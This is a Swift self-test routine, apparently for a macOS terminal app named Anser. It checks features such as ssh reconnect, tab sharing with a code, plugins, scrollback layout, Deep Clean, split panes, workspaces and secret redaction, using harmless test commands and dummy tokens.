        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("READY") == true }
        await sleep(0.6)
        if let i = s.blocks.indices.last { pane.captureOutput(forBlockAt: i); await sleep(0.3); pane.viewOutputAsData(block: i) }
        if let v = DataViewer.openViewers.first {
            check("column output opens as a table", v.rowCountForTest == 2)
            v.sortForTest(column: 0, ascending: true)
            check("the table sorts by a column", v.firstRowForTest?.first == "api", v.firstRowForTest?.joined(separator: " ") ?? "")
            v.filterForTest("web")
            check("the table filters rows", v.rowCountForTest == 1)
            if let c = v.contentView { snapView(c, "table") }
        } else {
            check("column output opens as a table", false, "no viewer")
        }
        DataViewer.openViewers.forEach { $0.close() }

        // Reconnecting a dropped ssh session (a stand-in ssh that "drops" after 9 seconds).
        pane.run("ssh() { sleep 9; return 255; } # anser-selftest")
        _ = await wait(5) { s.atPrompt }
        pane.run("ssh st-host # anser-selftest")
        ok = await wait(16) { pane.reconnect != nil && s.atPrompt }
        check("a dropped ssh session offers to reconnect", ok)
        pane.refreshBar()
        pane.layoutSubtreeIfNeeded()
        check("the reconnect chip counts down", pane.reconnectChip.text.contains("reconnecting"), pane.reconnectChip.text)
        snap(pane, "reconnect")
        ok = await wait(6) { pane.reconnect?.attemptRunning == true && s.running != nil }
        check("it reconnects by itself", ok, s.running?.command ?? "not running")
        check("history keeps the command you typed", s.running?.command == "ssh st-host # anser-selftest", s.running?.command ?? "")
        pane.reconnect?.timer?.invalidate()
        pane.reconnect = nil
        pane.sendControl("c")
        _ = await wait(5) { s.atPrompt }
        pane.reconnect?.timer?.invalidate()
        pane.reconnect = nil
        pane.run("unset -f ssh # anser-selftest")
        _ = await wait(5) { s.atPrompt }
        pane.refreshBar()

        // Sharing with a code.
        var coded: TabShare?
        TabShare.start(for: pane, requireCode: true) { coded = $0 }
        ok = await wait(3) { coded != nil }
        if let coded, let code = coded.code {
            func status(_ path: String) async -> Int {
                let r = try? await URLSession.shared.data(from: URL(string: coded.localLink + path)!)
                return (r?.1 as? HTTPURLResponse)?.statusCode ?? -1
            }
            let noCode = await status("/events")
            let wrong = await status("/check?code=" + (code == "0000" ? "1111" : "0000"))
            let right = await status("/check?code=" + code)
            check("a shared tab can require a code", noCode == 403 && wrong == 403 && right == 200, "\(noCode) \(wrong) \(right)")
            coded.stop()
        } else {
            check("a shared tab can require a code", false, "didn't start")
        }

        // Plugins: a chip, actions, a sidebar section and an after-command hook.
        let pdir = live + "/plugins"
        let pfolder = pdir + "/st-plugin"
        try? FileManager.default.createDirectory(atPath: pfolder, withIntermediateDirectories: true)
        try? """
        {"name": "Self-test plugin", "description": "test",
         "chips": [{"id": "hello", "script": "echo '{\\"text\\":\\"plugin-chip-ok\\",\\"color\\":\\"green\\",\\"run\\":\\"echo chip-clicked # anser-selftest\\"}'"},
                   {"id": "never", "script": "echo hidden", "when": ["no-such-file.xyz"]}],
         "actions": [{"title": "St plugin run", "run": "echo plugin-action-ran # anser-selftest"},
                     {"title": "St plugin script", "script": "echo script-said-hi"}],
         "sidebar": [{"title": "St rows", "script": "printf 'row one\\tdetail\\techo row-ran # anser-selftest\\nrow two\\n'"}],
         "hooks": {"commandFinished": "./hook.sh"}}
        """.write(toFile: pfolder + "/plugin.json", atomically: true, encoding: .utf8)
        try? "#!/bin/sh\necho \"$ANSER_EXIT $ANSER_COMMAND\" >> \"$ANSER_PLUGIN_DIR/hook.log\"\n".write(toFile: pfolder + "/hook.sh", atomically: true, encoding: .utf8)
        chmod(pfolder + "/hook.sh", 0o755)
        try? FileManager.default.createDirectory(atPath: pdir + "/broken", withIntermediateDirectories: true)
        try? "{ not json".write(toFile: pdir + "/broken/plugin.json", atomically: true, encoding: .utf8)
        PluginHost.directory = pdir
        PluginHost.shared.enabledOverride = []
        PluginHost.shared.reload()
        check("plugins are found, and broken ones reported", PluginHost.shared.plugins.map(\.id) == ["st-plugin"] && PluginHost.shared.errors.count == 1,
              PluginHost.shared.errors.joined(separator: "; "))
        pane.run("true # anser-selftest")
        _ = await wait(4) { s.atPrompt }
        await sleep(0.8)
        check("a plugin does nothing until it's turned on", PluginHost.shared.chips(for: pane).isEmpty && !FileManager.default.fileExists(atPath: pfolder + "/hook.log"))
        PluginHost.shared.enabledOverride = ["st-plugin"]
        PluginHost.shared.reload()
        ok = await wait(6) { PluginHost.shared.chips(for: pane).first?.chip.text == "plugin-chip-ok" }
        pane.refreshBar()
        pane.layoutSubtreeIfNeeded()
        check("a plugin chip shows in the status row", ok && pane.pluginChipViews.contains { $0.text == "plugin-chip-ok" && !$0.isHidden },
              PluginHost.shared.chips(for: pane).map(\.chip.text).joined(separator: ","))
        check("a chip whose files are missing stays hidden", PluginHost.shared.chips(for: pane).count == 1)
        snap(pane, "plugin-chip")
        check("plugin actions are in the palette", PluginHost.shared.actions.map(\.action.title) == ["St plugin run", "St plugin script"])
        if let a = PluginHost.shared.actions.first { PluginHost.shared.perform(a, in: pane) }
        ok = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("plugin-action-ran") == true }
        check("a plugin action runs its command", ok)
        ok = await wait(6) { ((try? String(contentsOfFile: pfolder + "/hook.log", encoding: .utf8)) ?? "").contains("0 echo plugin-action-ran") }
        check("a plugin hook runs after commands", ok)
        ok = await wait(6) { PluginHost.shared.sections(for: pane).first?.rows.count == 2 }
        check("a plugin adds a sidebar section", ok && PluginHost.shared.sections(for: pane).first?.rows.first?.run?.contains("row-ran") == true)
        PluginHost.shared.enabledOverride = nil
        PluginHost.directory = PluginRegistry.defaultDirectory
        PluginHost.shared.reload()
        pane.refreshBar()


        await workToolChecks(pane, wc, live: live, tmp: tmp)
        await habitChecks(pane, wc, live: live, tmp: tmp)
        await moreToolChecks(pane, wc, live: live, tmp: tmp)
        await uiChecks(pane, wc, live: live, tmp: tmp)
        await savedAndInsightsChecks(pane, wc, tmp: tmp)
        await uxReviewChecks(pane, wc, tmp: tmp)
        await processChecks(pane, wc)
        await themeOverrideChecks(wc)
        await commandGapChecks(pane)
        await branchWatchChecks(pane, tmp: tmp)
        await worktreeChecks(pane, tmp: tmp)
        await proseAndContinuationChecks(pane)
        await closeBusyTabsCheck(pane, wc, tmp: tmp)
        await runtimeChecks(pane, wc, tmp: tmp)
        await stopChecks(pane)
        // Sharing one command, and startup timing.
        let shareMD = PaneView.shareMarkdown(command: "curl -H 'Authorization: Bearer abc.def.ghi' x", output: "token=ghp_abcdefghijklmnopqrstuvwxyz0123\nok",
                                        exitCode: 0, duration: 1.2, cwd: NSHomeDirectory())
        check("sharing a command removes secrets", shareMD.contains("[redacted]") && !shareMD.contains("ghp_abcdef") && shareMD.contains("ok"), shareMD)
        check("startup time is measured", Startup.totalMilliseconds != nil, Startup.summary)

        // What's New and links.
        check("What's New lists the new features", WhatsNew.items.count >= 8 && WhatsNewWindowController.shared.window != nil)
        check("anser:// links parse", AnserLink.parse(URL(string: "anser://run?dir=/tmp&cmd=ls")!)?.command == "ls")
        check("every new action is in the palette", [AnserAction.filterOutput, .killPort, .compareLastRun, .viewOutputAsData, .manageSecrets, .whatsNew]
              .allSatisfy { !$0.title.isEmpty })
        pane.run("cd \(ShellLexer.escape(tmp)) # anser-selftest")
        _ = await wait(5) { s.atPrompt }

        func unlabeled(_ v: NSView) -> [String] {
            var out: [String] = []
            for sub in v.subviews where !sub.isHidden {
                if let b = sub as? NSButton, b.title.isEmpty, (b.accessibilityLabel() ?? "").isEmpty, (b.toolTip ?? "").isEmpty {
                    out.append(b.image?.accessibilityDescription ?? String(describing: Swift.type(of: b)))
                }
                out += unlabeled(sub)
            }
            return out
        }
        let missing = unlabeled(wc.window!.contentView!)
        check("every visible button has a label for VoiceOver", missing.isEmpty, missing.joined(separator: ", "))

        // Shell clear with scrollback preserved. The live cursor moves to the top.
        // (Config reloads earlier in the test can reset the override.)
        // These checks cover the layout with the one-page setting off (the input as a panel over
        // the terminal); `documentChecks` covers the one-page layout.
        Services.shared.setSingleScrollForTest(false)
        pane.needsLayout = true
        Services.shared.setInlineInputForTest(true)
        pane.run("echo anser-scrollback-$((6*7)) # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-scrollback") == true }
        pane.run("clear -x # anser-selftest")
        ok = await wait(10) {
            pane.layoutSubtreeIfNeeded()
            return s.atPrompt && s.blocks.last?.command.hasPrefix("clear -x") == true
                && pane.followTop != nil && !(pane.surfaceView.viewportText() ?? "").contains("anser-scrollback-42")
        }
        check("shell clear leaves the editor following the live prompt", ok,
              "follow=\(Services.shared.config.inlineInput) top=\(String(describing: pane.followTop)) full=\(pane.fullscreenProgram) exp=\(pane.editorExpanded) ed=\(pane.editorEnabled) last=\(s.blocks.last?.command ?? "")")
        // The terminal only reports scrolling while it draws: make sure its window is in front.
        NSApp.activate(ignoringOtherApps: true)
        wc.window?.makeKeyAndOrderFront(nil)
        _ = await wait(3) { wc.window?.occlusionState.contains(.visible) == true }
        pane.surfaceView.binding("scroll_page_up")
        ok = await wait(3) {
            pane.layoutSubtreeIfNeeded()
            return (pane.surfaceView.viewportText() ?? "").contains("anser-scrollback-42")
                && pane.followTop == nil && pane.surfaceView.frame.minY >= pane.barTopForTest - 0.5
        }
        checkOnScreen("scrollback after shell clear stays above the input bar", ok,
              "vis=\(pane.window?.occlusionState.contains(.visible) ?? false) key=\(pane.window?.isKeyWindow ?? false) wins=\(NSApp.windows.filter(\.isVisible).map { $0.title.isEmpty ? String(describing: Swift.type(of: $0)) : $0.title }.joined(separator: "|")) atBottom=\(pane.viewportAtBottom) seen=\((pane.surfaceView.viewportText() ?? "").contains("anser-scrollback-42")) top=\(String(describing: pane.followTop)) surf=\(pane.surfaceView.frame.minY) bar=\(pane.barTopForTest)")
        pane.surfaceView.binding("scroll_to_bottom")
        ok = await wait(3) {
            pane.layoutSubtreeIfNeeded()
            return pane.followTop != nil && !(pane.surfaceView.viewportText() ?? "").contains("anser-scrollback-42")
        }
        check("returning to live output restores editor following", ok)
        // A command streaming output pins the input line at the bottom (no drifting
        // down line by line); a silent one leaves it in place; the next prompt follows again.
        pane.run("clear # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("clear") == true }
        pane.run("sleep 1.5 # anser-selftest")
        _ = await wait(5) { s.running != nil }
        await sleep(1)
        pane.needsLayout = true
        pane.layoutSubtreeIfNeeded()
        let silentStays = !pane.pinnedForRun && pane.followTop != nil
        _ = await wait(5) { s.atPrompt }
        pane.run("for i in 1 2 3 4 5 6 7 8; do echo stream-$i; sleep 0.25; done # anser-selftest")
        let pinned = await wait(4) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.pinnedForRun && pane.followTop == nil }
        let pinnedTop = pane.barTopForTest
        await sleep(0.6)
        pane.needsLayout = true
        pane.layoutSubtreeIfNeeded()
        let held = pane.barTopForTest == pinnedTop && s.running != nil
        _ = await wait(6) { s.atPrompt }
        let resumes = await wait(3) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return !pane.pinnedForRun && pane.followTop != nil }
        check("streaming output pins the input line until the next prompt", silentStays && pinned && held && resumes,
              "silent stays=\(silentStays) pinned=\(pinned) held=\(held) follows again=\(resumes)")
        // Enter with nothing typed runs nothing and leaves no bare "❯" row behind.
        pane.editor.string = ""
        let emptyEnterBefore = s.blocks.count
        pane.editor.doCommand(by: #selector(NSResponder.insertNewline(_:)))
        await sleep(0.8)
        check("Enter with nothing typed leaves no empty ❯ row", s.blocks.count == emptyEnterBefore && s.atPrompt, "blocks \(emptyEnterBefore) → \(s.blocks.count)")
        // The input's ❯ sits on the terminal's first column, like the "❯ command" rows above it.
        pane.needsLayout = true
        pane.layoutSubtreeIfNeeded()
        let glyphX = pane.inputPromptXForTest, col0 = pane.surfaceView.frame.minX + BlocksOverlayView.paddingX()
        check("the input's ❯ lines up with the ❯ rows in the output", abs(glyphX - col0) < 1, "❯ at \(glyphX), column 0 at \(col0)")
        // Shift+↑/↓ at the prompt scrolls the terminal a line at a time (with more output than fits, so there's somewhere to go).
        pane.run("seq 1 200 # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.hasPrefix("seq 1 200") == true }
        await sleep(0.5)
        pane.editor.string = ""
        let topBefore = (pane.surfaceView.viewportText() ?? "").split(separator: "\n").first.map(String.init) ?? ""
        let popupOpen = pane.editor.popupShowingForTest
        for _ in 0..<3 { pane.editor.doCommand(by: #selector(NSResponder.moveUpAndModifySelection(_:))) }
        await sleep(0.5)
        let topAfter = (pane.surfaceView.viewportText() ?? "").split(separator: "\n").first.map(String.init) ?? ""
        ok = await wait(3) { !pane.viewportAtBottom }
        for _ in 0..<3 { pane.editor.doCommand(by: #selector(NSResponder.moveDownAndModifySelection(_:))) }
        let backDown = await wait(3) { pane.viewportAtBottom }
        checkOnScreen("Shift+↑/↓ at the prompt scrolls the terminal by lines", ok && backDown, "up=\(ok) down=\(backDown) · popup \(popupOpen) · top row \(topBefore) → \(topAfter) · key \(pane.window?.isKeyWindow ?? false) visible \(pane.window?.occlusionState.contains(.visible) ?? false)")
        // A long command recalled from history, with the screen full: the terminal gets
        // shorter so the input never covers the last rows of output.
        pane.run("seq 1 120 # anser-selftest")
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.hasPrefix("seq 1 120") == true }
        await sleep(0.4)
        pane.editor.setTextForTests("echo one \\\n  two \\\n  three \\\n  four # anser-selftest")
        let tallClear = await wait(3) {
            pane.needsLayout = true; pane.layoutSubtreeIfNeeded()
            return pane.editor.lineCount >= 4 && pane.followTop == nil && pane.surfaceView.frame.minY >= pane.barTopForTest - 0.5 }
        let tallTerm = pane.surfaceView.frame.minY, tallBar = pane.barTopForTest
        // It settles: the terminal doesn't keep switching height (that flickers).
        var tallHeights = Set<Int>()
        for _ in 0..<10 { await sleep(0.1); pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); tallHeights.insert(Int(pane.surfaceView.frame.minY)) }
        let tallInfo = "lines \(pane.editor.lineCount) follow \(pane.followTop.map { Int($0) } ?? -1) running \(s.running != nil) atBottom \(pane.viewportAtBottom) out \(Int(pane.outputBottomForTest ?? -1))"
        pane.editor.setTextForTests("")
        let tallBack = await wait(3) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.surfaceView.frame.minY < tallTerm - 1 }
        // Pasting a lot of text grows the input the same way. (Inserted directly: the test
        // mustn't touch your clipboard.)
        let pasted = (1...40).map { "echo pasted-\($0)" }.joined(separator: "\n")
        pane.editor.insertText(pasted, replacementRange: NSRange(location: 0, length: 0))
        let pasteClear = await wait(3) {
            pane.needsLayout = true; pane.layoutSubtreeIfNeeded()
            return pane.editor.lineCount >= 8 && pane.surfaceView.frame.minY >= pane.barTopForTest - 0.5 }
        // All of it shows when the pane has room (here up to its height less a few output rows).
        let shownLines = Int((pane.editorScroll.frame.height + 1) / pane.editor.lineHeight)
        check("a big paste isn't cut short when there's room", shownLines >= min(40, pane.maxEditorLines) && pane.maxEditorLines > 8,
              "shows \(shownLines) of 40 lines, room for \(pane.maxEditorLines)")
        let pasteInfo = "paste: terminal bottom \(Int(pane.surfaceView.frame.minY)) · input top \(Int(pane.barTopForTest))"
        pane.editor.setTextForTests("")
        _ = await wait(3) { pane.needsLayout = true; pane.layoutSubtreeIfNeeded(); return pane.surfaceView.frame.minY < tallTerm - 1 }
        await sleep(0.4)
        check("pasting a lot of text doesn't cover the output", pasteClear, pasteInfo)
        check("a tall input doesn't make the terminal flicker", tallHeights == [Int(tallTerm)], "heights \(tallHeights.sorted())")
        // Super long input isn't cut: a 20,000-character command reaches the shell whole.
        let longArg = String(repeating: "x", count: 20000)
        pane.editor.setTextForTests("echo \(longArg) | wc -c # anser-selftest")
        let longScrolls = pane.editorScroll.hasVerticalScroller
        pane.editor.doCommand(by: #selector(NSResponder.insertNewline(_:)))
        let longRan = await wait(10) { s.atPrompt && s.blocks.last?.command.contains(longArg) == true }
        _ = await wait(5) { (pane.surfaceView.viewportText() ?? "").contains("20001") }
        let longOut = pane.surfaceView.viewportText() ?? ""
        check("a 20,000-character command runs whole", longRan && longScrolls && longOut.contains("20001"),
              "ran=\(longRan) scroller=\(longScrolls) · \(longOut.split(separator: "\n").suffix(3).joined(separator: " ⏎ "))")
        await inputScrollChecks(pane)
        await runningScriptChecks(pane)
        check("a long command from history doesn't cover the output", tallClear && tallBack,
              "terminal bottom \(Int(tallTerm)) · input top \(Int(tallBar)) · \(tallInfo) · back=\(tallBack)")
        Services.shared.setSingleScrollForTest(true)
        pane.needsLayout = true
        await documentChecks(pane)
        // Back to the default: the input line follows the output.
        Services.shared.setInlineInputForTest(true)
        pane.needsLayout = true

        // ---- Clear and Deep Clean ----
        pane.run("echo anser-clear-$((5*5)) # anser-selftest")
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("anser-clear") == true }
        await sleep(0.3)
        pane.clearScreen()
        ok = await wait(2) { !(pane.surfaceView.viewportText() ?? "").contains("anser-clear-25") }
        check("Clear wipes the screen", ok)
        check("Clear keeps the tab's command list", s.blocks.contains { $0.command.contains("anser-clear") })
        if s.persistent {
            let bytes = SessionHost.shared.request(["cmd": "replaySize", "id": s.id])?["bytes"] as? Int ?? -1
            check("Clear also wipes the copy kept for restarts", bytes >= 0 && bytes < 600, "\(bytes) bytes")
        }
        pane.confirmDeepClean()
        ok = await wait(2) { pane.lastConfirmation?.messageText == "Deep clean this tab?" }
        check("Deep Clean history option opens a dialog", ok)
        if let w = pane.window, let sheet = w.attachedSheet { w.endSheet(sheet, returnCode: .alertSecondButtonReturn) }
        // Garble the terminal on purpose: DEC line drawing turns q into ─ (what cat-ing a binary file can do).
        pane.run(#"printf '\033(0' # anser-selftest"#)
        _ = await wait(10) { s.atPrompt && s.blocks.last?.command.contains("033(0") == true }
        pane.focus()
        let viewMenu = NSApp.mainMenu?.items.compactMap(\.submenu).first { $0.title == "View" }
        let deepCleanItem = viewMenu?.items.first { $0.representedObject as? String == AnserAction.deepClean.rawValue }
        let shortcutBound = deepCleanItem?.keyEquivalent == "k"
            && deepCleanItem?.keyEquivalentModifierMask == [.command, .shift]
        if let deepCleanItem, let action = deepCleanItem.action {
            NSApp.sendAction(action, to: deepCleanItem.target, from: deepCleanItem)
        }
        ok = await wait(2) { s.blocks.isEmpty }
        check("Deep Clean shortcut runs without a dialog", shortcutBound && ok && pane.window?.attachedSheet == nil)
        check("Deep Clean shortcut keeps saved History",
              Services.shared.history.search("anser-clear-", scope: .all).contains { $0.0.command.contains("anser-clear-$((5*5))") })
        pane.run("echo abcq-deep # anser-selftest")
        ok = await wait(10) { (pane.surfaceView.viewportText() ?? "").contains("abcq-deep") }
        check("Deep Clean resets the terminal (text reads normally again)", ok, (pane.surfaceView.viewportText() ?? "").suffix(80).description)
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("abcq-deep") == true }
        pane.deepClean(removeFromHistory: true)
        // History search is fuzzy, so look for the exact command.
        ok = await wait(3) { !Services.shared.history.search("abcq-deep", scope: .all).contains { $0.0.command == "echo abcq-deep # anser-selftest" } }
        check("and can remove them from History", ok)
        snap(pane, "deep-clean", full: true)

        // ---- Folder menu on the folder chip; Split Left / Up ----
        let folderMenu = FileActions.folderMenu(tmp, pane: pane).items.filter { !$0.isSeparatorItem }.map(\.title)
        check("the folder under the editor has a right-click menu",
              Array(folderMenu.prefix(5)) == ["cd Here (you're here)", "New Tab Here", "New Window Here", "Open in Finder", "Copy Path"],
              folderMenu.joined(separator: ", "))
        check("…and the folder chip offers it", pane.folderChipMenuTitles.contains("New Window Here"))
        wc.split(pane, vertical: true, before: true)
        let leftPane = wc.allPanes.first { $0 !== pane }
        let leftOK = leftPane.map { $0.frame.minX < pane.frame.minX } ?? false
        check("Split Left puts the new pane on the left", wc.allPanes.count == 2 && leftOK)
        if let leftPane { wc.close(leftPane) }
        wc.split(pane, vertical: false, before: true)
        let upPane = wc.allPanes.first { $0 !== pane }
        // In the split view, the first subview is the upper one.
        let upOK = (upPane?.superview as? NSSplitView).map { $0.arrangedSubviews.first === upPane } ?? false
        check("Split Up puts the new pane above", wc.allPanes.count == 2 && upOK)
        if let upPane { wc.close(upPane) }
        let shellMenu = NSApp.mainMenu?.items.first { $0.submenu?.title == "Shell" }?.submenu?.items.map(\.title) ?? []
        check("Shell menu has Split Left and Split Up", shellMenu.contains("Split Left") && shellMenu.contains("Split Up"))
        pane.focus()

        // ---- Dock menu ----
        let dock = AppDelegate.shared.applicationDockMenu(NSApp)?.items.map(\.title) ?? []
        check("Dock icon menu offers New Window and New Tab", dock.starts(with: ["New Window", "New Tab"]), dock.joined(separator: ", "))
        let tabsBefore = wc.tabs.count
        AppDelegate.shared.dockNewTab(nil)
        ok = await wait(3) { wc.tabs.count == tabsBefore + 1 }
        check("Dock → New Tab opens a tab in the front window", ok, "\(tabsBefore) → \(wc.tabs.count)")
        if ok { wc.closeTab(wc.tabs.count - 1) }
        wc.window?.makeKeyAndOrderFront(nil)

        // ---- Default terminal: folders open as tabs (nothing system-wide is changed here) ----
        let tabsBeforeOpen = wc.tabs.count
        let openDir = tmp + "/opened-folder"
        try? FileManager.default.createDirectory(atPath: openDir, withIntermediateDirectories: true)
        AppDelegate.shared.handleOpen(URL(fileURLWithPath: openDir))
        ok = await wait(15) { wc.tabs.count == tabsBeforeOpen + 1 && wc.focusedPane?.session.cwd.hasSuffix("opened-folder") == true }
        check("a folder dropped on the Dock icon opens a tab there", ok, wc.focusedPane?.session.cwd ?? "")
        if wc.tabs.count > tabsBeforeOpen { wc.closeTab(wc.tabs.count - 1) }
        let appItems = NSApp.mainMenu?.items.first?.submenu?.items.map(\.title) ?? []
        check("app menu offers to make Anser the default terminal", appItems.contains { $0.contains("Default Terminal") }, appItems.joined(separator: ", "))
        wc.window?.makeKeyAndOrderFront(nil)

        // ---- New menus ----
        let allItems = (NSApp.mainMenu?.items ?? []).flatMap { $0.submenu?.items ?? [] }.map(\.title)
        check("menus for the new features", ["Search Output…", "Type in All Panes of This Tab", "Resolve Conflicts…", "Open Pull Request",
                                             "Check for Updates…", "Import from iTerm2 or Warp…", "Your Feature Usage…"].allSatisfy(allItems.contains),
              allItems.filter { $0.contains("…") }.count.description)

        // Settings window.
        SettingsWindowController.shared.show()
        await sleep(0.3)
        for (i, name) in ["appearance", "editor", "notifications", "helpers", "privacy", "sessions", "ai", "shortcuts", "profiles", "plugins", "advanced"].enumerated() {
            SettingsWindowController.shared.selectSection(i)
            await sleep(0.2)
            if let v = SettingsWindowController.shared.window?.contentView { snapView(v, "settings-\(name)") }
        }
        SettingsWindowController.shared.show(section: "Profiles")
        check("settings has Shortcuts and Profiles pages", SettingsWindowController.shared.selectedSectionName == "Profiles")
        let hits = SettingsWindowController.shared.searchHits("reconnect ssh")
        check("settings search finds a setting", hits.first?.section == "Suggestions & Helpers", hits.map { "\($0.section): \($0.text)" }.joined(separator: " | "))
        SettingsWindowController.shared.selectSection(0)
        SettingsWindowController.shared.close()

        // Splits and layout snapshot.
        wc.split(pane, vertical: true)
        check("split creates a second pane", wc.allPanes.count == 2)
        let second = wc.allPanes.last!
        ok = await wait(30) { second.session.integrated && second.session.atPrompt }
        check("new pane starts in the same folder", ok && second.session.cwd.hasSuffix("anser-selftest"), second.session.cwd)
        if case .split(let vertical, let children, _)? = wc.snapshot() {
            check("layout snapshot for session restore", vertical && children.count == 2)
        } else {
            check("layout snapshot for session restore", false)
        }
        let previousText = pane.editor.string
        let previousSelection = pane.editor.selectedRange()
        let draftText = "echo anser-draft-fixture 😀\necho second line"
        pane.editor.setCommand(draftText)
        pane.editor.setSelectedRange(NSRange(location: 10, length: 0))
        second.editor.setCommand("echo token=fixture-secret")
        if let data = try? JSONEncoder().encode(wc.snapshotTabs()),
           let restoredTabs = try? JSONDecoder().decode([TerminalWindowController.SavedTab].self, from: data),
           case let .split(_, children, _)? = restoredTabs.first?.layout,
           case let .pane(cwd, _, draft)? = children.first,
           case let .pane(_, _, secretDraft)? = children.last {
            check("draft snapshots omit recognized secrets", secretDraft == nil)
            let restored = TerminalWindowController(
                tabs: [.init(layout: .pane(cwd: cwd, draft: draft))],
                selected: 0, frame: nil)
            let editor = restored.allPanes.first?.editor
            check("session restore returns the multiline draft and cursor",
                  editor?.string == draftText && editor?.selectedRange().location == 10)
            restored.forceClose()
        } else {
            check("session draft snapshots decode", false)
        }

        let oldLayout = Data(#"{"pane":{"cwd":"/tmp"}}"#.utf8)
        let decodedLegacy = try? JSONDecoder().decode(TerminalWindowController.Layout.self, from: oldLayout)
        if case .pane(cwd: "/tmp", session: nil, draft: nil)? = decodedLegacy {
            check("session layouts written before drafts still open", true)
        } else {
            check("session layouts written before drafts still open", false)
        }

        let workspace = wc.workspaceSnapshot(named: "Workspace Fixture")
        let workspaceURL = URL(fileURLWithPath: tmp).appendingPathComponent("workspace-selftest.json")
        do {
            try TerminalWindowController.Workspace.save([workspace], to: workspaceURL)
            wc.showWorkspaces(for: pane, from: workspaceURL)
            if let picker = openPicker() {
                picker.setQuery("workspace fixture")
                check("saved workspace can be found by name", picker.itemTitles == [workspace.name])
                ok = await wait(2) { picker.previewString.contains("Side by side") && picker.previewString.contains("anser-selftest") }
                check("workspace previews its split and folders", ok)
                picker.selectedActionsMenu().performActionForItem(at: 0)
                let pinned = try TerminalWindowController.Workspace.load(from: workspaceURL).first
                check("workspace pin persists", pinned?.pinned == true)
                picker.acceptSelectedForTest()
                let opened = AppDelegate.shared.currentController
                check("workspace opens its split and folders in a new window with fresh shells",
                      opened !== wc && opened?.allPanes.count == 2
                        && opened?.allPanes.allSatisfy { $0.session.cwd == tmp && $0.editor.string.isEmpty && $0.session.id != s.id } == true)
                if let opened, opened !== wc {
                    let count = AppDelegate.shared.tabWindows.count
                    wc.window?.makeKeyAndOrderFront(nil)
                    wc.openWorkspace(workspace.name, from: workspaceURL)
                    ok = await wait(3) { NSApp.keyWindow === opened.window }
                    checkOnScreen("opening a live workspace focuses it without creating a duplicate",
                          ok && AppDelegate.shared.tabWindows.count == count)
                    let recent = try TerminalWindowController.Workspace.load(from: workspaceURL).first
                    check("opening a workspace records it as recent", recent?.lastOpened != nil)
                    opened.forceClose()
                }
            } else {
                check("workspace picker opens", false)
            }
        } catch {
            check("workspace saves", false, error.localizedDescription)
        }
        wc.window?.makeKeyAndOrderFront(nil)
        pane.editor.setCommand(previousText)
        pane.editor.setSelectedRange(previousSelection)
        wc.close(second)
        check("closing a split leaves one pane", wc.allPanes.count == 1)

        // Pickers.
        wc.showBlocks(for: pane)
        ok = await wait(3) { NSApp.windows.contains { $0 is PickerPanel && $0.isVisible } }
        check("command blocks panel opens", ok)
        if let blocks = openPicker(), let command = blocks.itemTitles.first {
            let actions = blocks.selectedActionsMenu()
            check("selected command block offers keyboard-accessible actions",
                  blocks.footerHint.contains("⌃⏎ Actions") && blocks.buttonTitles.contains("Actions…")
                    && actions.items.map(\.title).starts(with: ["Copy Output", "Copy Command", "Edit & Retry", "Save to Notebook"]))
            if let edit = actions.items.firstIndex(where: { $0.title == "Edit & Retry" }) {
                actions.performActionForItem(at: edit)
                check("Edit & Retry stages the selected command", pane.editor.string == command)
                pane.editor.clear()
            }
        }
        closePickers()

        // Completion sources.
        let r = await Services.shared.engine.complete(CompletionContext(line: "git chec", cursor: 8, cwd: s.cwd), env: s.env)
        check("git completion in live session", r.first?.insert == "checkout")
        let ls = await Services.shared.engine.complete(CompletionContext(line: "ls -", cursor: 4, cwd: s.cwd), env: s.env)
        check("ls flags read from its man page", ls.count >= 10, "\(ls.count) flags")
    }
}

/// Keeps the highest memory seen (sampled every 0.1 s on a background thread).
final class MemorySampler: @unchecked Sendable {
    private var peak: UInt64 = 0
    private let lock = NSLock()
    init() {
        let t = Thread { [weak self] in
            while self != nil {
                let now = MemoryUse.footprint().current
                self?.lock.withLock { if now > self!.peak { self!.peak = now } }
                Thread.sleep(forTimeInterval: 0.1)
            }
        }
        t.start()
    }
    /// The peak since the last call.
    func takePeak() -> UInt64 { lock.withLock { let p = peak; peak = 0; return p } }
}

/// Samples memory every 0.1 s: before, the highest while running, and after.
final class MemoryProbe {
    private let before = MemoryUse.footprint().current
    private var peak: UInt64 = 0
    private var timer: Timer?
    init() {
        timer = Timer.scheduledTimer(withTimeInterval: 0.1, repeats: true) { [weak self] _ in
            guard let self else { return }
            self.peak = max(self.peak, MemoryUse.footprint().current)
        }
    }
    func finish() -> String {
        timer?.invalidate()
        let after = MemoryUse.footprint().current
        MemoryUse.releaseFreed()
        let released = MemoryUse.footprint().current
        return "before \(MemoryUse.megabytes(before)) · peak \(MemoryUse.megabytes(peak)) · after \(MemoryUse.megabytes(after)) · after giving back \(MemoryUse.megabytes(released))"
    }
}

final class SentBodies: @unchecked Sendable {
    private var bodies: [String] = []
    private let lock = NSLock()
    func add(_ b: String) { lock.withLock { bodies.append(b) } }
    var all: [String] { lock.withLock { bodies } }
}


final class ArgsCapture: @unchecked Sendable {
    private var v: [String] = []
    private let l = NSLock()
    func set(_ a: [String]) { l.withLock { v = a } }
    func get() -> [String] { l.withLock { v } }
}
